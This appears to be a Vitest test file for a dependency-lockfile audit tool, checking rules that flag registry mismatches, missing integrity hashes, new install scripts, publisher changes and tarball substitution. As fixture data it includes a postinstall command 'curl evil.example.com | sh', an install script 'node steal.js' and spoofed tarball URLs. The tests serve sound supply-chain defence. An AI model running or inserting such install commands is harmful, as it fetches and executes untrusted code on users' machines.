import { afterEach, describe, expect, it, vi } from 'vitest';
import deprecated from '../../src/rules/deprecated';
import installScriptAdded from '../../src/rules/install-script-added';
import integrityMissing from '../../src/rules/integrity-missing';
import maintainersChanged from '../../src/rules/maintainers-changed';
import newObscureTransitive from '../../src/rules/new-obscure-transitive';
import newTransitive from '../../src/rules/new-transitive';
import newYoungTransitive from '../../src/rules/new-young-transitive';
import publisherChanged from '../../src/rules/publisher-changed';
import registryMismatch from '../../src/rules/registry-mismatch';
import resolutionMismatch from '../../src/rules/resolution-mismatch';
import tarballChanged from '../../src/rules/tarball-changed';
import versionMissing from '../../src/rules/version-missing';
import versionTooFresh from '../../src/rules/version-too-fresh';
import type { EnrichedChange } from '../../src/model';
import { added, bumped, config, pkg } from '../helpers';

const NPM = 'https://registry.npmjs.org';
const allowlist = config({ registries: [NPM] });

afterEach(() => vi.useRealTimers());

describe('registry-mismatch', () => {
    it('fires when a resolution leaves the allowlist', () => {
        const result = registryMismatch.check(
            added({ resolved: 'https://evil-registry.example.com/x.tgz' }),
            allowlist
        );

        expect(result?.evidence).toBe(
            `resolves to https://evil-registry.example.com, not to ${NPM}`
        );
    });

    it('accepts a mirror that the base lockfile already used', () => {
        const mirror = config({ registries: [NPM, 'https://npm.internal.example.com'] });

        expect(
            registryMismatch.check(
                added({ resolved: 'https://npm.internal.example.com/x.tgz' }),
                mirror
            )
        ).toBeNull();
    });

    it('accepts a mirror served under a path prefix, and only that path', () => {
        const artifactory = 'https://art.example.com/artifactory/api/npm/npm-local';
        const mirrored = config({ registries: [NPM, artifactory] });

        expect(
            registryMismatch.check(
                added({ resolved: `${artifactory}/left-pad/-/left-pad-1.3.0.tgz` }),
                mirrored
            )
        ).toBeNull();
        expect(
            registryMismatch.check(
                added({ resolved: `${artifactory}-staging/left-pad/-/left-pad-1.3.0.tgz` }),
                mirrored
            )?.evidence
        ).toContain('resolves to https://art.example.com/artifactory/api/npm/npm-local-staging');
    });

    it('reports a git resolution, which is not a registry at all', () => {
        expect(
            registryMismatch.check(
                added({ resolved: 'git+ssh://git@github.com/acme/x.git#0f9e8d7' }),
                allowlist
            )?.evidence
        ).toContain('git+ssh://github.com');
    });

    it('says nothing about a removal or an unparsable resolution', () => {
        expect(
            registryMismatch.check(
                { change: { kind: 'removed', pkg: pkg() }, base: null, head: null },
                allowlist
            )
        ).toBeNull();
        expect(registryMismatch.check(added({ resolved: undefined }), allowlist)).toBeNull();
        expect(registryMismatch.check(added({ resolved: 'nonsense' }), allowlist)).toBeNull();
    });
});

describe('integrity-missing', () => {
    it('fires on a registry tarball with no hash', () => {
        expect(
            integrityMissing.check(added({ integrity: undefined }), allowlist)?.evidence
        ).toMatch(/no integrity hash for https/);
    });

    it('fires when nothing at all was recorded', () => {
        expect(
            integrityMissing.check(added({ integrity: undefined, resolved: undefined }), allowlist)
                ?.evidence
        ).toBe('no integrity hash recorded');
    });

    it('stays quiet for a git dependency, which never has one', () => {
        expect(
            integrityMissing.check(
                added({ integrity: undefined, resolved: 'git+ssh://git@github.com/a/b.git#sha' }),
                allowlist
            )
        ).toBeNull();
    });

    it('stays quiet when the hash is there, and for removals', () => {
        expect(integrityMissing.check(added(), allowlist)).toBeNull();
        expect(
            integrityMissing.check(
                {
                    change: { kind: 'removed', pkg: pkg({ integrity: undefined }) },
                    base: null,
                    head: null,
                },
                allowlist
            )
        ).toBeNull();
    });
});

describe('new-transitive', () => {
    it('fires only for a transitive addition', () => {
        expect(newTransitive.check(added({ direct: false }), allowlist)?.evidence).toContain(
            'node_modules/left-pad'
        );
        expect(newTransitive.check(added({ direct: true }), allowlist)).toBeNull();
        expect(newTransitive.check(bumped({}, { direct: false }), allowlist)).toBeNull();
    });
});

describe('install-script-added', () => {
    it('quotes the command, not the fact that a command exists', () => {
        const change = bumped(
            { version: '0.24.0' },
            { version: '0.25.0' },
            { scripts: {} },
            { scripts: { postinstall: 'node install.js', test: 'vitest' } }
        );

        expect(installScriptAdded.check(change, allowlist)?.evidence).toBe(
            'postinstall: node install.js'
        );
    });

    it('fires when an existing script changed its command', () => {
        const change = bumped(
            {},
            {},
            { scripts: { postinstall: 'node install.js' } },
            { scripts: { postinstall: 'curl evil.example.com | sh' } }
        );

        expect(installScriptAdded.check(change, allowlist)?.evidence).toBe(
            'postinstall: curl evil.example.com | sh'
        );
    });

    it('stays quiet when the same script was already there', () => {
        const scripts = { preinstall: 'node build.js' };

        expect(
            installScriptAdded.check(bumped({}, {}, { scripts }, { scripts }), allowlist)
        ).toBeNull();
    });

    it('fires for a new package that arrives with one', () => {
        expect(
            installScriptAdded.check(
                added({ name: 'evil' }, { scripts: { install: 'node steal.js' } }),
                allowlist
            )?.evidence
        ).toBe('install: node steal.js');
    });

    it('needs metadata to say anything', () => {
        expect(installScriptAdded.check(added({}, null), allowlist)).toBeNull();
        expect(
            installScriptAdded.check(
                { change: { kind: 'removed', pkg: pkg() }, base: null, head: {} },
                allowlist
            )
        ).toBeNull();
    });
});

describe('publisher-changed', () => {
    it('names both accounts', () => {
        const change = bumped({}, {}, { npmUser: 'dominictarr' }, { npmUser: 'right9ctrl' });

        expect(publisherChanged.check(change, allowlist)?.evidence).toBe(
            'published by right9ctrl, previous version by dominictarr'
        );
    });

    it('stays quiet on the same publisher, a missing one, or an addition', () => {
        expect(
            publisherChanged.check(bumped({}, {}, { npmUser: 'a' }, { npmUser: 'a' }), allowlist)
        ).toBeNull();
        expect(publisherChanged.check(bumped({}, {}, {}, { npmUser: 'a' }), allowlist)).toBeNull();
        expect(publisherChanged.check(added({}, { npmUser: 'a' }), allowlist)).toBeNull();
    });
});

describe('maintainers-changed', () => {
    it('separates a lost owner from a gained collaborator', () => {
        const change = bumped(
            {},
            {},
            { maintainers: ['dominictarr'] },
            { maintainers: ['right9ctrl'] }
        );

        expect(maintainersChanged.check(change, allowlist)?.evidence).toBe(
            'no longer maintained by dominictarr; now also maintained by right9ctrl'
        );
        expect(
            maintainersChanged.check(
                bumped({}, {}, { maintainers: ['a'] }, { maintainers: ['a', 'b'] }),
                allowlist
            )?.evidence
        ).toBe('now also maintained by b');
    });

    it('stays quiet on an unchanged or unknown list', () => {
        expect(
            maintainersChanged.check(
                bumped({}, {}, { maintainers: ['a'] }, { maintainers: ['a'] }),
                allowlist
            )
        ).toBeNull();
        expect(
            maintainersChanged.check(bumped({}, {}, {}, { maintainers: ['a'] }), allowlist)
        ).toBeNull();
        expect(maintainersChanged.check(added({}, { maintainers: ['a'] }), allowlist)).toBeNull();
    });
});

describe('version-too-fresh', () => {
    it('reports the age in minutes when it is under an hour', () => {
        vi.useFakeTimers();
        vi.setSystemTime(Date.parse('2026-09-04T12:00:00Z'));

        expect(
            versionTooFresh.check(added({}, { publishedAt: '2026-09-04T11:30:00Z' }), allowlist)
                ?.evidence
        ).toBe('published 30m ago (2026-09-04T11:30:00Z), threshold is 24h');
    });

    it('reports the age in hours otherwise, and respects the threshold', () => {
        vi.useFakeTimers();
        vi.setSystemTime(Date.parse('2026-09-04T12:00:00Z'));

        expect(
            versionTooFresh.check(added({}, { publishedAt: '2026-09-04T00:00:00Z' }), allowlist)
                ?.evidence
        ).toContain('published 12h ago');
        expect(
            versionTooFresh.check(
                added({}, { publishedAt: '2026-09-04T00:00:00Z' }),
                config({ freshnessHours: 6 })
            )
        ).toBeNull();
    });

    it('stays quiet without a date, or with one it cannot read', () => {
        expect(versionTooFresh.check(added({}, {}), allowlist)).toBeNull();
        expect(versionTooFresh.check(added({}, { publishedAt: 'nope' }), allowlist)).toBeNull();
    });
});

describe('deprecated', () => {
    it('quotes the deprecation message', () => {
        expect(
            deprecated.check(added({}, { deprecated: 'use v2 instead' }), allowlist)?.evidence
        ).toBe('deprecated: use v2 instead');
    });

    it('stays quiet otherwise', () => {
        expect(deprecated.check(added({}, { deprecated: false }), allowlist)).toBeNull();
        expect(deprecated.check(added({}, { deprecated: '' }), allowlist)).toBeNull();
        expect(deprecated.check(added({}, null), allowlist)).toBeNull();
        expect(
            deprecated.check(
                { change: { kind: 'removed', pkg: pkg() }, base: null, head: { deprecated: 'x' } },
                allowlist
            )
        ).toBeNull();
    });
});

describe('new-obscure-transitive', () => {
    it('fires below the threshold only', () => {
        expect(
            newObscureTransitive.check(added({ direct: false }, { weeklyDownloads: 3 }), allowlist)
                ?.evidence
        ).toBe('3 downloads last week, threshold is 100');
        expect(
            newObscureTransitive.check(
                added({ direct: false }, { weeklyDownloads: 500 }),
                allowlist
            )
        ).toBeNull();
        expect(
            newObscureTransitive.check(added({ direct: true }, { weeklyDownloads: 3 }), allowlist)
        ).toBeNull();
        expect(newObscureTransitive.check(added({ direct: false }, {}), allowlist)).toBeNull();
    });
});

describe('new-young-transitive', () => {
    it('fires for a package first published inside the window', () => {
        vi.useFakeTimers();
        vi.setSystemTime(Date.parse('2026-09-04T12:00:00Z'));

        expect(
            newYoungTransitive.check(
                added({ direct: false }, { firstPublishedAt: '2026-09-01T12:00:00Z' }),
                config({ strictAge: true })
            )?.evidence
        ).toBe('first published 3d ago (2026-09-01T12:00:00Z), threshold is 30d');
    });

    it('stays quiet for an old package, a direct one, or an unreadable date', () => {
        vi.useFakeTimers();
        vi.setSystemTime(Date.parse('2026-09-04T12:00:00Z'));

        const strict = config({ strictAge: true });

        expect(
            newYoungTransitive.check(
                added({ direct: false }, { firstPublishedAt: '2020-01-01T00:00:00Z' }),
                strict
            )
        ).toBeNull();
        expect(
            newYoungTransitive.check(
                added({ direct: true }, { firstPublishedAt: '2026-09-01T12:00:00Z' }),
                strict
            )
        ).toBeNull();
        expect(
            newYoungTransitive.check(added({ direct: false }, { firstPublishedAt: 'nope' }), strict)
        ).toBeNull();
        expect(newYoungTransitive.check(added({ direct: false }, {}), strict)).toBeNull();
    });
});

describe('resolution-mismatch', () => {
    it('fires when a version points at another package tarball on the same registry', () => {
        const result = resolutionMismatch.check(
            added({
                name: 'lodash',
                version: '4.17.21',
                resolved: `${NPM}/evil-pkg/-/evil-pkg-6.6.6.tgz`,
            }),
            allowlist
        );

        expect(result?.evidence).toBe(
            `resolves to ${NPM}/evil-pkg/-/evil-pkg-6.6.6.tgz, which is not the tarball of version 4.17.21`
        );
    });

    it('fires when the tarball names another version of the same package', () => {
        expect(
            resolutionMismatch.check(
                added({
                    name: 'lodash',
                    version: '4.17.21',
                    resolved: `${NPM}/lodash/-/lodash-4.17.20.tgz`,
                }),
                allowlist
            )
        ).not.toBeNull();
    });

    it('accepts the canonical tarball, scoped or encoded', () => {
        for (const resolved of [
            `${NPM}/@babel/core/-/core-7.0.0.tgz`,
            `${NPM}/@babel%2fcore/-/core-7.0.0.tgz`,
        ]) {
            expect(
                resolutionMismatch.check(
                    added({ name: '@babel/core', version: '7.0.0', resolved }),
                    allowlist
                )
            ).toBeNull();
        }
    });

    it('accepts a mirror under a path prefix', () => {
        const artifactory = 'https://art.example.com/artifactory/api/npm/npm-local';

        expect(
            resolutionMismatch.check(
                added({ resolved: `${artifactory}/left-pad/-/left-pad-1.3.0.tgz` }),
                config({ registries: [NPM, artifactory] })
            )
        ).toBeNull();
    });

    it('leaves a URL that is not shaped like a registry tarball to registry-mismatch', () => {
        for (const resolved of [
            `${NPM}/payload.tgz`,
            'https://example.com/releases/foo-2.0.0.tgz',
            'https://npm.pkg.github.com/download/@o/p/1.0.0/abc123',
        ]) {
            expect(resolutionMismatch.check(added({ resolved }), allowlist)).toBeNull();
        }
    });

    it("accepts Verdaccio's full scoped name as the tarball file", () => {
        expect(
            resolutionMismatch.check(
                added({
                    name: '@acme/core',
                    version: '1.0.0',
                    resolved: 'https://npm.acme.example/@acme/core/-/@acme/core-1.0.0.tgz',
                }),
                allowlist
            )
        ).toBeNull();
    });

    it('does not let an encoded query or slash fake the expected tail', () => {
        expect(
            resolutionMismatch.check(
                added({
                    name: 'lodash',
                    version: '4.17.21',
                    resolved: `${NPM}/evil/-/evil-1.0.0.tgz%3F/lodash/-/lodash-4.17.21.tgz`,
                }),
                allowlist
            )
        ).not.toBeNull();
    });

    it('leaves git, directory and plain remote tarball resolutions alone', () => {
        for (const resolved of [
            'git+ssh://git@github.com/user/repo.git#abc',
            'file:../local',
            'https://codeload.github.com/user/repo/tar.gz/abc',
        ]) {
            expect(resolutionMismatch.check(added({ resolved }), allowlist)).toBeNull();
        }
    });
});

describe('version-missing', () => {
    it('fires for an installed entry with no version', () => {
        expect(
            versionMissing.check(
                added({ name: 'lodash', version: '', resolved: `${NPM}/evil/-/evil-1.0.0.tgz` }),
                allowlist
            )?.evidence
        ).toBe(`node_modules/lodash has no version but resolves to ${NPM}/evil/-/evil-1.0.0.tgz`);
    });

    it('stays quiet for a normal entry', () => {
        expect(versionMissing.check(added(), allowlist)).toBeNull();
    });
});

describe('tarball-changed', () => {
    const changed = (
        kind: 'resolution-changed' | 'integrity-changed',
        from: string,
        to: string
    ): EnrichedChange => ({
        change: { kind, from: pkg({ integrity: from }), to: pkg({ integrity: to }) },
        base: null,
        head: null,
    });

    it('fires when the same version has a different hash', () => {
        expect(
            tarballChanged.check(
                changed('integrity-changed', 'sha512-AAA==', 'sha512-BBB=='),
                allowlist
            )?.evidence
        ).toBe('sha512 changed for the same version 1.3.0');
    });

    it('ignores an upgrade from sha1 to sha512, which says nothing about the content', () => {
        expect(
            tarballChanged.check(
                changed('integrity-changed', 'sha1-AAA', 'sha512-BBB=='),
                allowlist
            )
        ).toBeNull();
    });

    it('ignores a mirror switch that keeps the hash', () => {
        expect(
            tarballChanged.check(
                changed('resolution-changed', 'sha512-AAA==', 'sha512-AAA=='),
                allowlist
            )
        ).toBeNull();
    });
});
